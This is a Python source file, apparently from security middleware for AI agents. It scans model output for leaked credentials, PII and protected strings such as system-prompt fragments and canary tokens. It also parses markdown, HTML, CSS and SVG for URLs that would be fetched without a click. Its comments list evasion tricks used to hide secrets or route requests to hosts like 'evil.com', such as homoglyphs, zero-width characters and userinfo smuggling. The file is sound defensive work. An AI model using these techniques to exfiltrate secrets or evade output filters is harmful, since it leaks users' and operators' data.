    def check(self, text: str) -> list[Violation]:
        return _also_decoded(text, self._check)

    def _check(self, text: str) -> list[Violation]:
        _, findings = redact_text(
            text, include_pii=False, max_scan_chars=len(text), raw=True, escapes=False
        )
        return [Violation(self.name, f"{f.kind} detected in output", self.action) for f in findings]

    def sanitize(self, text: str) -> str:
        return redact_text(
            text, include_pii=False, max_scan_chars=len(text), raw=True, escapes=False
        )[0]


class PIIValidator:
    """US SSNs and Luhn-valid payment card numbers."""

    name = "pii"

    def __init__(self, action: Action = Action.REDACT) -> None:
        self.action = action

    def check(self, text: str) -> list[Violation]:
        return _also_decoded(text, self._check)

    def _check(self, text: str) -> list[Violation]:
        _, findings = redact_text(text, max_scan_chars=len(text), raw=True)
        return [
            Violation(self.name, f"{f.kind} detected in output", self.action)
            for f in findings
            if f.category == "pii"
        ]

    def sanitize(self, text: str) -> str:
        # Redact only PII here; secrets are handled by SecretLeakValidator.
        out: list[str] = []
        _, findings = redact_text(text, max_scan_chars=len(text), raw=True)
        cursor = 0
        for f in findings:
            if f.category != "pii":
                continue
            out.append(text[cursor : f.start])
            out.append(f"[REDACTED:{f.kind}]")
            cursor = f.end
        out.append(text[cursor:])
        return "".join(out)


_DLP_ACTIONS = {
    "monitor": Action.WARN,
    "allowed": Action.WARN,
    "redact": Action.REDACT,
    "block": Action.BLOCK,
}


class DlpValidator:
    """Credentials, non-human identities and PII under a :class:`DlpPolicy` (one pass).

    Violations keep the names of the validators this replaces (``secret_leak`` and ``pii``)
    and carry the match, without its value, in ``detail``.
    """

    name = "dlp"

    def __init__(self, policy: DlpPolicy = DEFAULT_DLP, surface: str = "output") -> None:
        self.policy = policy
        self.surface = surface

    def check(self, text: str) -> list[Violation]:
        return _also_decoded(text, self._check)

    def _check(self, text: str) -> list[Violation]:
        result = self.policy.scan(text, self.surface)
        return [
            Violation(
                "pii" if m.category == "pii" else "secret_leak",
                f"{m.kind} detected in {self.surface}",
                _DLP_ACTIONS[m.action],
                m.audit(),
            )
            for m in result.matches
        ]

    def sanitize(self, text: str) -> str:
        return self.policy.scan(text, self.surface).text


def _continues(ch: str) -> bool:
    """A combining mark, or a Hangul vowel or final-consonant jamo: in decomposed text it
    belongs to the character (or syllable) before it."""
    return (
        bool(unicodedata.combining(ch)) or "\u1160" <= ch <= "\u11ff" or "\ud7b0" <= ch <= "\ud7ff"
    )


def _skips(ch: str, gap: bool) -> tuple[bool, bool]:
    """Whether ProtectedStringValidator ignores folded character ``ch`` (whitespace, or a mark
    on whitespace), and whether the next one follows whitespace. ``gap``: whether ``ch`` does.
    Holdback counts the window with this too, so padding the check ignores cannot fill it."""
    if ch.isspace() or (gap and _continues(ch)):
        return True, True
    return False, False


skips = _skips


def _find(haystack: str, needle: str) -> Iterator[int]:
    """Starts of ``needle`` in ``haystack`` (both from ``_norm``), except where the marks or
    jamo after a match compose (NFC) with its last character into another one: "jose" is not
    in "josé" (NFD "jose" + U+0301), nor "드" in "든". A mark with no precomposed form
    ("1" + U+0332) leaves the match: it fails closed."""
    end = len(needle)
    last = end - 1
    while last > 0 and _continues(needle[last]):
        last -= 1
    tail = needle[last:]
    whole = unicodedata.normalize("NFC", tail)
    at = haystack.find(needle)
    while at != -1:
        j = stop = at + end
        # shortcut: 32 chars of the run after a match keep this linear; a mark past them that
        # would compose leaves the match (fail closed). Raise if that ever misfires.
        while stop < len(haystack) and stop - j < 32 and _continues(haystack[stop]):
            stop += 1
        if unicodedata.normalize("NFC", tail + haystack[j:stop]).startswith(whole):
            yield at
        at = haystack.find(needle, at + 1)


_BARE_MIN = 12  # letters and digits a protected string needs to be matched stripped


# Lisu and Cherokee capitals that read as Latin ones (casefold leaves Lisu as is and folds
# Cherokee small letters to these capitals). shortcut: a hand list, not confusables.txt.
_BARE_LOOKALIKES = str.maketrans(
    "\ua4ee\ua4d0\ua4da\ua4d3\ua4f0\ua4dd\ua4d6\ua4e7\ua4f2\ua4d9\ua4d7\ua4e1\ua4df\ua4e0\ua4f3"
    "\ua4d1\ua4e3\ua4e2\ua4d4\ua4f4\ua4e6\ua4ea\ua4eb\ua4ec\ua4dc"
    "\u13aa\u13f4\u13df\u13a0\u13ac\u13c0\u13bb\u13ab\u13e6\u13de\u13b7\u13e2\u13a1\u13da\u13a2"
    "\u13d9\u13b3\u13c3",
    "abcdefghijklmnoprstuvwxyzabcdeghjklmprstvwz",
)


def _bare(norm: str, index: list[int]) -> tuple[str, list[int]]:
    """``norm`` (from ``_norm``, so decomposed) with combining marks and all but letters and
    digits removed, look-alike letters folded and every script's digits made ASCII, and the
    ``index`` entry of each kept character (none if ``index`` is empty). A mark on each
    character ("s\u0332k\u0332"), a Lisu "\ua4da" or Arabic-Indic digits hide a token from a
    plain comparison but not from a reader."""
    # Imported here: injection imports this module.
    from agentsec.middleware.injection import HOMOGLYPHS as _HOMOGLYPHS

    chars: list[str] = []
    kept: list[int] = []
    for i, ch in enumerate(norm.translate(_HOMOGLYPHS).translate(_BARE_LOOKALIKES)):
        if (digit := unicodedata.digit(ch, None)) is not None:
            ch = str(digit)
        elif not ch.isalnum():
            continue
        chars.append(ch.lower() if ch.isascii() else ch)
        kept.append(i)
    return "".join(chars), [index[i] for i in kept] if index else []


bare = _bare


class ProtectedStringValidator:
    """Blocks output containing strings that must never leave the system.

    Register system-prompt fragments, internal hostnames, canary tokens. The match ignores
    case, whitespace, invisible characters and Unicode normalization form (NFC or NFD,
    fullwidth or plain). It will not catch a model that re-encodes the secret (base64,
    ROT13, etc.); treat it as a tripwire, not a guarantee.
    """

    name = "protected_string"

    def __init__(self, protected: Iterable[str], action: Action = Action.BLOCK) -> None:
        self._protected = [p for p in protected if p]
        self.action = action

    @staticmethod
    def _norm(text: str) -> tuple[str, list[int]]:
        """``text`` folded (invisible characters dropped, fullwidth and other compatibility
        forms made plain), without whitespace, case-folded and canonically decomposed (NFD,
        combining marks in canonical order), plus, for each character, the index in ``text``
        it came from. A zero-width space, a fullwidth letter or "e" + U+0301 for U+00E9 inside
        a canary hid it from a plain comparison but not from whoever reads the output."""
        folded, origin = _folded(text)
        chars: list[str] = []
        index: list[int] = []
        gap = False
        for i, ch in enumerate(folded):
            # A mark on a space is not part of the word before it; dropping it keeps
            # "canary \u0301" a match (see _find, which rejects a match whose last letter
            # the text composes into another).
            skip, gap = _skips(ch, gap)
            if skip:
                continue
            low = ch.casefold()
            if not low.isascii():
                low = unicodedata.normalize("NFD", unicodedata.normalize("NFD", ch).casefold())
            chars += low
            index += [origin[i] if origin is not None else i] * len(low)
        # Canonical ordering: a run of combining marks sorted by combining class (stable), each
        # mapped to the run's last index so a match ending inside the run covers all of it.
        run = 0
        for j in range(len(chars) + 1):
            if j < len(chars) and unicodedata.combining(chars[j]):
                continue
            if j - run > 1:
                chars[run:j] = sorted(chars[run:j], key=unicodedata.combining)
                index[run:j] = [max(index[run:j])] * (j - run)
            run = j + 1
        return "".join(chars), index

    def _found(self, text: str, protected: Iterable[str]) -> Iterator[tuple[str, int, int]]:
        """Each match in ``text`` as (protected string, start, end). A token-like string of 12
        or more letters and digits (see ``_random``) is also looked for as ``_bare`` reads it,
        on both sides: "s.k-h.t", '"sk-h" + "t..."' or a Cyrillic "а" for "a" hides it from a
        plain comparison but not from a reader. Other strings (an operator's words or names)
        only plainly: stripped, they would match across word breaks."""
        haystack, index = self._norm(text)
        bare: tuple[str, list[int]] | None = None
        for p in protected:
            needle = self._norm(p)[0]
            if not needle:
                continue
            for at in _find(haystack, needle):
                yield p, index[at], index[at + len(needle) - 1] + 1
            stripped = _bare(needle, [])[0]
            if len(stripped) < _BARE_MIN or not self._random(stripped):
                continue
            if bare is None:
                bare = _bare(haystack, index)
            at = bare[0].find(stripped)
            while at != -1:
                yield p, bare[1][at], bare[1][at + len(stripped) - 1] + 1
                at = bare[0].find(stripped, at + 1)

    @staticmethod
    def _random(stripped: str) -> bool:
        """Whether a protected string reads as a token (letters and digits mixed), so it is
        also matched stripped. A word-like one ("ACME-INTERNAL", "Project Nightingale") would
        match across words ("Acme internal tools", "nightingale-style")."""
        return any(c.isdigit() for c in stripped) and any(c.isalpha() for c in stripped)

    def _spans(self, text: str) -> list[tuple[int, int]]:
        return [(start, end) for _, start, end in self._found(text, self._protected)]

    def check(self, text: str) -> list[Violation]:
        return _also_decoded(text, self._check)

    def _check(self, text: str) -> list[Violation]:
        return [
            Violation(self.name, "protected string present in output", self.action)
            for _ in dict.fromkeys(p for p, _, _ in self._found(text, self._protected))
        ]

    def sanitize(self, text: str) -> str:
        # check() ignores case, whitespace and invisible characters, so removal must too:
        # replacing the literal string would report "redacted" while leaving a spaced-out or
        # zero-width-split copy in the output. Overlapping matches are merged (also when the
        # overlap is a spaced-out copy across whitespace); adjacent ones stay separate.
        merged: list[list[int]] = []
        for start, end in sorted(self._spans(text)):
            if merged and start < merged[-1][1]:
                merged[-1][1] = max(merged[-1][1], end)
            else:
                merged.append([start, end])
        out: list[str] = []
        cursor = 0
        for start, end in merged:
            out += [text[cursor:start], "[REDACTED:protected]"]
            cursor = end
        out.append(text[cursor:])
        return "".join(out)


# After an image's closing "]": an inline destination, or a reference label. Reference
# labels cannot contain brackets and are capped at 999 characters.
# A destination ends where CommonMark ends it, or the host is judged from a prefix: a pointy
# one ("<...>", group 1) holds spaces and ends at the first unescaped ">"; a bare one (group
# 2) ends only at an ASCII space or control, so NBSP and U+3000 are part of it, and a
# backslash escape ("\)", "\@", "\>") is a character, not an end.
# Reads must not overlap, or one per "]" is quadratic (a long run of "![]("). So the scheme
# part and the path stop at a bracket (escaped or not), and only the authority, from the
# first "/" to the next unescaped "/", "?", "#" or ")", reads through brackets: there a "]"
# can be userinfo ("https://ok.com]@evil.com") or an IPv6 host, so the whole host is always
# read. Two authorities never overlap, because each one ends at the next "/".
# A bare destination also holds balanced parentheses, nested up to 32 deep as in cmark and
# markdown-it, so "https://ok.com:(a)@evil.com" is read whole. When a "(" is left open
# (unbalanced, or a bracket inside the pair), _md_dest reads again with _MD_DEST_LOOSE, which
# runs to the first ")" as before.
def _parens(atom: str, depth: int = 32) -> str:
    """Any run of ``atom`` (which matches no parenthesis) and balanced pairs around such runs."""
    inner = atom
    for _ in range(depth):
        inner = rf"{atom}|\((?:{inner})*\)"
    return f"(?:{inner})*"


parens = _parens


_MD_POINTY = r"\(\s*(?:<((?:\\.|[^<>\n\\])*)>"
_MD_DEST = re.compile(
    rf"{_MD_POINTY}|<?("
    + _parens(r"\\[^\x00-\x20\x7f\[\]]|[^()\x00-\x20\x7f\[\]/\\]")
    + "(?:/+"
    + _parens(r"\\[^\x00-\x20\x7f]|[^()/?#\x00-\x20\x7f\\]")
    + ")?"
    + _parens(r"\\[^\x00-\x20\x7f\[\]]|[^()\x00-\x20\x7f\[\]\\]")
    + "))"
)
_MD_DEST_LOOSE = re.compile(
    rf"{_MD_POINTY}|<?((?:\\[^\x00-\x20\x7f\[\]]|[^)\x00-\x20\x7f\[\]/\\])*"
    r"(?:/+(?:\\[^\x00-\x20\x7f]|[^/?#)\x00-\x20\x7f\\])*)?"
    r"(?:\\[^\x00-\x20\x7f\[\]]|[^)\x00-\x20\x7f\[\]\\])*))"
)
# A link shows its text: "[text](destination title)" (group 2), "[text][label]" (group 3),
# "[text][]" or "[text]" when the label is defined. An image ("![alt](...)") shows its alt
# text at most (nothing once loaded, or a pixel), so its "!" goes too.
_MD_LINK = re.compile(
    r"!?\[([^\[\]]*+)\](?:(\(\s*+(?:<[^<>\n]*+>|"
    + _parens(r"\\[^\x00-\x20\x7f]|[^()\\\x00-\x20\x7f]")
    + r""")(?:\s++(?:"[^"\n]*+"|'[^'\n]*+'|\([^()\n]*+\)))?\s*+\))|\[([^\[\]]*+)\])?"""
)
_MD_DEFINED = re.compile(r"^[ \t>]*\[([^\[\]]{1,999})\]:", re.MULTILINE)


def _link_texts(text: str, alt: bool = True) -> str:
    """Links replaced by their text, images by their alt text (or by nothing, ``alt=False``:
    a loaded image shows none). Other brackets stay: "[REDACTED:kind]" shows as is."""
    labels = {" ".join(m[1].split()).casefold() for m in _MD_DEFINED.finditer(text)}

    def shown(m: re.Match[str]) -> str:
        label = m[3] or m[1]
        if not (m[2] or " ".join(label.split()).casefold() in labels):
            return m[0]
        return m[1] if alt or m[0][0] != "!" else ""

    # An image inside a link ("[![](i)](x)", a badge) shows only once both are read.
    for _ in range(8):  # shortcut: nesting past 8 levels stays partly unread; loop on if seen
        if (text := _MD_LINK.sub(shown, prev := text)) == prev:
            break
    return text


_MD_ESCAPE = re.compile(r"\\([!-/:-@\[-`{-~])")
# A backslash escape or a character reference, decoded together in one pass as CommonMark does.
# No CommonMark digit limits: markdown-it also decodes zero-padded refs such as "&#00000064;".
_MD_UNESCAPE = re.compile(
    r"\\([!-/:-@\[-`{-~])|&(?:#[xX][0-9a-fA-F]{1,30}|#[0-9]{1,31}|[A-Za-z][A-Za-z0-9]{1,31});"
)
# A label holds no unescaped bracket; an escaped one ("[a\\]b]") is allowed, as in CommonMark.
_MD_LABEL = re.compile(r"\[((?:\\[\s\S]|[^\[\]\\]){0,999})\]")
_MD_BRACKET = re.compile(r"\\.|!?\[|\]", re.DOTALL)
# The first line end cannot be a bare "\r" before "\n": one CRLF is not a blank line.
_BLANK_LINE = re.compile(r"(?:\r\n|\r(?!\n)|\n)[ \t]*(?:\r\n|\r|\n)")
# Where a paragraph may end before a blank line (a fence, heading, setext or thematic line,
# quote, list item or HTML block start), and a "|" that may split GFM table cells. A superset:
# splitting at one that is not real re-pairs the backtick runs after it, so _code_spans never
# splits here; a paragraph with a pair across one gets no spans, which fails closed.
_SPAN_BREAK = re.compile(r"(?:\r\n|\r(?!\n)|\n)[ \t]*(?=[<>#=_~+*-]|```|\d{1,9}[.)]|\[\^)|\|")
# A definition can sit inside blockquotes and list items ("> [r]: ...", "- [r]: ...") and its
# destination can start on the next line. Any indent is accepted: a superset (indented code
# too), which fails closed. A lone "\r" is a line end too (CommonMark), not only "\n".
# A GFM footnote definition ("[^1]: [r]: //x") is a container too, and its definitions are
# global. Matches overlap (a lookahead at every line start), so a match that reads "[^1]:" as
# a label, or takes the next line as its destination, cannot hide a definition on that line.
# cmark and micromark drop a leading BOM before parsing; any line may start with one here.
_MD_REF_DEF = re.compile(
    r"(?:^|(?<=\r))(?=\ufeff?(?:[ \t]*(?:>|[-+*][ \t]|\d{1,9}[.)][ \t]"
    r"|\[\^(?:\\[\s\S]|[^\[\]\\]){1,999}\]:))*[ \t]*\[((?:\\[\s\S]|[^\[\]\\]){1,999})\]:"
    r"[ \t]*(?:(?:\r\n|\r|\n)[ \t>]*)?(?:<((?:\\.|[^<>\n\\])*)>|<?([^\x00-\x20\x7f]+)))",
    re.MULTILINE,
)
_FETCH_ATTRS = {"src", "poster", "background", "data"}
# Elements whose href is fetched without a click: stylesheets/preloads and SVG resources.
# <base> too: it re-bases every relative fetch after it (images included) onto its host.
_FETCH_HREF_TAGS = {"link", "image", "use", "feimage", "base", "script"}  # SVG <script href>
# SVG animation can point an image's href anywhere: <set attributeName=href to=...>.
_ANIMATE_TAGS = {"set", "animate"}
_ANIMATE_ATTRS = {"to", "from", "by", "values"}
# Markup an SVG <style>'s CSS text leaves out. A comment ends at "-->", "--!>" or an abrupt
# "<!-->", or runs to the end unclosed; a tag ends at the next "<" or ">": each scan is linear.
_FOREIGN_MARKUP = re.compile(r"<!--(?:-?>|[\s\S]*?(?:--!?>|\Z))|<!\[CDATA\[|\]\]>|<[^<>]*>")
# Comments, CDATA markers and self-closing tags, then an innermost element with its content
# (no "<" inside). Possessive, so a long name or attribute run is scanned once per start.
# A <style> itself is kept: removing it would remove the CSS being read.
_FOREIGN_LEAF = re.compile(r"<!--(?:-?>|[\s\S]*?(?:--!?>|\Z))|<!\[CDATA\[|\]\]>|<[A-Za-z][^<>]*/>")
_CHILD_ELEMENT = re.compile(
    r"<((?!style\b)[A-Za-z][^\t\n\f\r /<>]*+)[^<>]*+>[^<]*+</\1[\t\n\f\r ]*+>", re.IGNORECASE
)
_CHILD_PASSES = 8
# A <style> element's text, to its end tag or the next <style>. The tag name must end there,
# so a custom element such as <style-guide> is not one.
_STYLE_START = re.compile(r"<style(?=[\s/>])", re.IGNORECASE)
STYLE_START = _STYLE_START
_STYLE_END = re.compile(r"</style(?=[\s/>])", re.IGNORECASE)
STYLE_END = _STYLE_END
# What a <style> nested deeper than _CHILD_PASSES reads as: an untrusted fetch with data.
_NESTED_FETCH = " url(https://nested-style.invalid/?nested=1)"
# A srcset comma, written or as a character reference ("&#44;" splits a browser's list too).
_SRCSET_COMMA = re.compile(r",|&(?:#0*44|#x0*2c);?|&comma;", re.IGNORECASE)
SRCSET_COMMA = _SRCSET_COMMA
# HTML splits srcset and ping on ASCII whitespace only: a raw U+00A0 is part of the URL.
_ASCII_WS = "\t\n\f\r "
_ASCII_WS_RUN = re.compile(f"[{_ASCII_WS}]+")
# A quoted url() value is read whole (an unclosed one to the end), so a leading space or tab
# inside the quotes, which the URL parser strips, does not hide it. An unquoted one ends only
# at CSS whitespace: "//ok.com\xa0@evil.com" is one value, with host evil.com.
# These run on _css_unescape output, where an escaped quote, parenthesis, backslash or space
# is still escaped ("\'"): it is a character of the value, not its end. _css_value decodes.
_CSS_URL = re.compile(
    r"""url\([\t\n\f\r ]*(?:"((?:\\.|[^"\\])*)"?|'((?:\\.|[^'\\])*)'?"""
    r"""|((?:\\.|[^"')\\\t\n\f\r ])+))""",
    re.IGNORECASE | re.DOTALL,
)
# The string an @import names, read where _css_gap_end says the gap after the keyword ends.
_CSS_IMPORT_STRING = re.compile(r""""((?:\\.|[^"\\])+)|'((?:\\.|[^'\\])+)""", re.DOTALL)
_CSS_WS = re.compile(r"\s*")
# An unclosed comment runs to the end; one lazy scan per comment keeps a scan linear.
_CSS_COMMENT = r"/\*[\s\S]*?(?:\*/|\Z)"
# image-set("a.png" 1x, ...) takes bare strings as well as url(); -webkit- included. The
# candidates run to the end of the declaration, not to the first ")": url() and type()
# candidates hold their own parentheses. A quoted string is stepped over whole, so a ";" or
# ">" inside one does not end the list; an unclosed one runs to the end. Matches never
# overlap, so this stays linear. The second reading steps over comments as the CSS tokenizer
# does, so a quote or ";" inside one ('image-set(/*"*/ "//x")') moves no string boundary;
# both are read, which fails closed.
_CSS_IMAGE_SETS = [
    re.compile(
        rf"""image-set\(((?:{comment}"(?:\\.|[^"\\])*"?|'(?:\\.|[^'\\])*'?|\\.|[^;{{}}<>"'\\])*)""",
        re.IGNORECASE | re.DOTALL,
    )
    for comment in ("", _CSS_COMMENT + "|")
]
_CSS_STRINGS = [
    re.compile(rf"""\\.|{comment}"((?:\\.|[^"\\])*)"?|'((?:\\.|[^'\\])*)'?""", re.DOTALL)
    for comment in ("", _CSS_COMMENT + "|")
]
# <meta http-equiv=refresh content="0; url='//x'">, read as the HTML refresh algorithm does:
# a delay, then ";", "," or whitespace, then an optional "url =" and an optional quote. Any
# meta content is read this way, which fails closed.
_REFRESH = re.compile(
    r"[\t\n\f\r ]*[\d.]+(?![^\t\n\f\r ;,])[\t\n\f\r ]*[;,]?[\t\n\f\r ]*"
    r"""(?:url[\t\n\f\r ]*=[\t\n\f\r ]*)?(?:"([^"]*)|'([^']*)|(.+))""",
    re.IGNORECASE | re.DOTALL,
)
_CSS_STRING = re.compile(r"""\\.|"((?:\\.|[^"\\])*)"?|'((?:\\.|[^'\\])*)'?""", re.DOTALL)
_CSS_SYNTAX = "\"'()\\ \t\n\r\f"  # kept escaped by _css_unescape
_CSS_KEPT = re.compile(r"\\(.)", re.DOTALL)
_CSS_NEWLINE = re.compile(r"\r\n?|\f")
_CSS_ESCAPE = re.compile(r"\\(?:([0-9a-fA-F]{1,6})[ \t\n\r\f]?|\n|(.))", re.DOTALL)
_NO_HOST = re.compile(r"(?:[a-z][a-z0-9+.-]*:)?[/\\]*", re.IGNORECASE)
# Stripped from both ends before a URL is read: the URL parser's C0 controls and space, plus
# the Unicode spaces a markdown renderer's JS trim() removes first (markdown-it's mdurl).
_URL_TRIM = "".join(map(chr, range(0x21))) + "\x85\xa0\u1680\u2000\u2001\u2002\u2003\u2004"
URL_TRIM = _URL_TRIM
_URL_TRIM += "\u2005\u2006\u2007\u2008\u2009\u200a\u2028\u2029\u202f\u205f\u3000\ufeff"
# Autolinks and bare URLs end only at an ASCII space or control, as in CommonMark and
# cmark-gfm: NBSP and U+3000 are part of "<https://ok.com\xa0@evil.com>" (host evil.com).
_URL = re.compile(r"https?://[^\x00-\x20<>\"')\]]+", re.IGNORECASE)
_AUTOLINK = re.compile(r"<([a-z][a-z0-9+.-]{1,31}:[^\x00-\x20<>]*)>", re.IGNORECASE)
_LINK_ATTRS = {"href", "xlink:href", "action", "formaction"}
# GFM extended autolinks: "www." text becomes an http link with no scheme written.
_WWW = re.compile(r"(?<![\w.@/-])www\.[^\x00-\x20<>\"')\]]+", re.IGNORECASE)
# GFM runs a bare URL on past ")", "]" and quotes, so before the first "/", "?" or "#" they are
# userinfo: "https://ok.com)@evil.com/" goes to evil.com. Group 1 is that authority. A match
# consumes its authority, and the next "https://" holds a "/", so the scan stays linear.
_BARE_AUTHORITY = re.compile(
    r"(?:https?://|(?<![\w.@/-])www\.)([^\x00-\x20<>/?#]*)(?:[/?#][^\x00-\x20<>\"')\]]*)?",
    re.IGNORECASE,
)


def _labels(text: str) -> set[str]:
    """A label's match keys: whitespace collapsed, case folded as cmark (Unicode case fold)
    and as markdown-it does (JS whitespace, which has U+FEFF, then toLowerCase().toUpperCase(),
    so "\u0131" matches "i"). Labels that share any key match, which fails closed."""
    plain = " ".join(text.replace("\ufeff", " ").split())
    return {plain.casefold(), plain.lower().upper()}


def _md_dest(m: re.Match[str]) -> str:
    """The destination an _MD_DEST match read. A bare one cut at a bracket (only so reads
    stay linear) keeps the cut, so "https:[@evil.com" is not read as the host-less "https:"."""
    if m[1] is not None:
        return m[1]
    if m.string.startswith("(", m.end()):
        m = _MD_DEST_LOOSE.match(m.string, m.start()) or m  # same start, so it always matches
    cut = re.match(r"\\?[\[\]]", m.string[m.end() : m.end() + 2])
    return m[2] + cut[0] if cut else m[2]


def _md_urls(dest: str | None) -> list[str]:
    """A markdown destination as written, with backslash escapes removed ("https\\://evil" is
    "https://evil"), and as a renderer reads it: escapes and character references decoded in
    one pass, so "\\&sol;" stays the text "&sol;" while "&#64;" is "@". All are checked, which
    fails closed (_fetch_hosts also decodes each one fully)."""
    if not dest:
        return []
    plain = _MD_ESCAPE.sub(r"\1", dest)
    rendered = _MD_UNESCAPE.sub(lambda m: m[1] or _unescape(m[0]), dest)
    return list(dict.fromkeys((dest, plain, rendered)))


def _fetched_urls(text: str) -> list[str]:
    """URLs a renderer fetches with no click: images, srcset, poster, stylesheets, CSS, and a
    <base> href (relative fetches after it go to its host)."""
    urls, refs = _md_images(text)
    # Every definition of a label counts, not only the first: one inside a code block is not
    # a definition to a renderer, so the "first" one cannot be picked reliably here.
    definitions: dict[str, list[str]] = {}
    for label, pointy, bare in _MD_REF_DEF.findall(text):
        for key in _labels(label):
            definitions.setdefault(key, []).extend(_md_urls(pointy or bare))
    if definitions:
        # A set: each referenced label's URLs are added once, however often it is used
        # (otherwise N references x M definitions of one label is quadratic).
        used = set().union(*map(_labels, refs))
        urls += dict.fromkeys(u for key in used & definitions.keys() for u in definitions[key])
    for tag_name, name, value in _html_attrs(text):
        urls += _attr_urls(tag_name, name, value)
    # Style attributes are HTML-decoded once, then CSS-decoded, before the URL is read. A
    # <style> element's text is not HTML-decoded at all, so the text is read as written too.
    # In SVG a <style> is foreign content: its comments, CDATA markers and child elements are
    # not CSS ("u<!---->rl("), so the text is also read with them removed (all of it: fails
    # closed).
    found = []
    foreign = css_decoded(_FOREIGN_MARKUP.sub("", text))
    for css in dict.fromkeys((css_decoded(text), _css_unescape(text), foreign, _child_text(text))):
        found += _CSS_URL.findall(css)
        closes = [m.start() for m in re.finditer(r"\*/", css)]
        gap_ends: dict[int, int] = {}
        for m in re.finditer("@import", css, re.IGNORECASE):
            if s := _CSS_IMPORT_STRING.match(css, _css_gap_end(css, m.end(), closes, gap_ends)):
                found.append(s.groups())
        for image_set, string in zip(_CSS_IMAGE_SETS, _CSS_STRINGS, strict=True):
            for args in image_set.findall(css):
                found += string.findall(args)
    return urls + list(dict.fromkeys(_CSS_KEPT.sub(r"\1", u) for g in found for u in g if u))


fetched_urls = _fetched_urls


def _child_text(text: str) -> str:
    """Text as an SVG <style>'s CSS: child elements dropped with their content ("u<b>zz</b>rl("
    is "url("), innermost first, at most _CHILD_PASSES levels; then any markup left. Each
    pass is linear. A <style> still holding child elements after that reads as a fetch."""
    text = _FOREIGN_LEAF.sub("", text)
    for _ in range(_CHILD_PASSES):
        inner = _CHILD_ELEMENT.sub("", text)
        if inner == text:
            break
        text = inner
    else:  # deeper nesting may still hide url() in a <style>: fail closed
        pieces = _STYLE_START.split(text)[1:]
        if any(_CHILD_ELEMENT.search(_STYLE_END.split(p, 1)[0]) for p in pieces):
            return css_decoded(_FOREIGN_MARKUP.sub("", text)) + _NESTED_FETCH
    return css_decoded(_FOREIGN_MARKUP.sub("", text))


def _attr_urls(tag_name: str, name: str, value: str) -> list[str]:
    """URLs one attribute fetches with no click (see _fetched_urls). List attributes are split
    as a browser does, after decoding character references, and as written, so sanitize finds
    each item in the text; any disagreement adds items."""
    if name in {"srcset", "imagesrcset"}:
        # "a.png 1x, b.png 2x": the URL is the first token of each candidate.
        return list(dict.fromkeys(
            _ASCII_WS_RUN.split(c.strip(_ASCII_WS))[0] for v in (_unescape(value), value)
            for c in _SRCSET_COMMA.split(v) if c.strip(_ASCII_WS)
        ))  # fmt: skip
    if tag_name in _ANIMATE_TAGS and name in _ANIMATE_ATTRS:
        return list(
            dict.fromkeys(
                u.strip() for v in (_unescape(value), value) for u in v.split(";") if u.strip()
            )
        )
    if name == "srcdoc" and tag_name == "iframe":  # its images load with no click
        return _fetched_urls(_unescape(value))
    if tag_name == "meta" and name == "content":  # http-equiv=refresh navigates
        return list(dict.fromkeys(
            u for v in (_unescape(value), value) if (m := _REFRESH.match(v))
            for u in m.groups() if u
        ))  # fmt: skip
    if name in _FETCH_ATTRS or (name in {"href", "xlink:href"} and tag_name in _FETCH_HREF_TAGS):
        return [value]
    return []


attr_urls = _attr_urls


def _css_gap_end(css: str, pos: int, closes: list[int], memo: dict[int, int]) -> int:
    """End of the whitespace and comments at ``pos``, which the CSS tokenizer skips, so
    '@import/**/"//x"' imports //x. Comments are found from the keyword, not from the start of
    the text: a "/*" earlier in prose, a string or another rule does not hide it.

    ``closes`` holds the start of each "*/", so no comment is scanned twice. ``memo`` maps
    a comment's end to the gap end after it: gaps after different @imports share a tail only
    after a shared comment end, so with it the scans stay linear."""
    seen = []
    while True:
        pos = _CSS_WS.match(css, pos).end()  # type: ignore[union-attr]
        if not css.startswith("/*", pos):
            break
        i = bisect.bisect_left(closes, pos + 2)  # "/*/" is not closed
        pos = closes[i] + 2 if i < len(closes) else len(css)
        if pos in memo:
            pos = memo[pos]
            break
        seen.append(pos)
    memo.update(dict.fromkeys(seen, pos))
    return pos


def _linked_urls(text: str) -> list[str]:
    """URLs a click follows: markdown inline and reference links, autolinks, HTML href on any
    tag (and ping), and bare http(s) and "www." URLs. A superset (code spans and unused definitions included), so
    an extra hit fails closed; each one goes through the same _fetch_host as an image."""
    urls = [
        u
        for t in re.finditer(r"\]", text)
        if (m := _MD_DEST.match(text, t.end()))
        for u in _md_urls(_md_dest(m))
    ]
    urls += [u for _, pointy, bare in _MD_REF_DEF.findall(text) for u in _md_urls(pointy or bare)]
    urls += _AUTOLINK.findall(text)
    for _, name, value in _html_attrs(text):
        if name in _LINK_ATTRS:
            urls.append(value)
        elif name == "ping":  # a click POSTs to each URL in the list, split after decoding
            urls += [u for v in (_unescape(value), value) for u in _ASCII_WS_RUN.split(v) if u]
    urls += [m[0] for m in _BARE_AUTHORITY.finditer(text) if "@" in m[1]]
    return list(dict.fromkeys(urls + _URL.findall(text) + _WWW.findall(text)))


def _html_attrs(text: str) -> Iterator[tuple[str, str, str]]:
    """(tag, attribute, value) for each attribute with a value; names lowercased.

    Tokenised as _InTagEventHandler does, in its comment-aware, comment-blind, no-"<" and
    every-"<" passes: a quote opens a value only right after "=", so
    the stray quote in ``<img alt=a"b src=//x>`` does not hide src, a fake tag's quote
    inside a comment does not swallow the real tag after "-->", and neither does a
    markdown non-tag's quoted value. Extra hits from any pass fail closed."""
    for tag, attrs in _html_tags(text):
        for name, value in attrs:
            yield tag, name, value


def _html_tags(text: str) -> Iterator[tuple[str, list[tuple[str, str]]]]:
    """(tag, [(attribute, value), ...]) per tag, tokenised as _html_attrs."""
    h = _InTagEventHandler
    for start, end in dict.fromkeys(h._tags(text)):
        tag = text[start:end]
        if tag[1] in "!?/":
            continue  # a comment
        name = re.match(r"<[^\t\n\f\r />]*", tag)[0]  # type: ignore[index]
        attrs = [
            (m[1].lower(), v)
            for m in h._ATTR.finditer(tag, len(name))
            if (v := m[3] or m[4] or m[5])
        ]
        yield name[1:].lower(), attrs


html_tags = _html_tags


def css_decoded(text: str) -> str:
    """Text as CSS reads it: HTML-decoded (style attributes), then CSS-decoded."""
    return _css_unescape(_unescape(text))


# A data: URL in a data: URL is read this many levels deep; deeper ones fail closed.
_DATA_URL_DEPTH = 2
_DATA_URL = re.compile(r"data:([^,]*),", re.IGNORECASE)
_DATA_BASE64 = re.compile(r";[ ]*base64\Z", re.IGNORECASE)
_BASE64_WS = re.compile(rb"[\t\n\f\r ]")


def _data_url_texts(url: str) -> list[str] | None:
    """The text a data: URL holds, read in UTF-8 and in each WHATWG encoding that can read
    its ASCII differently (its charset, an @charset rule or a BOM picks the one a browser
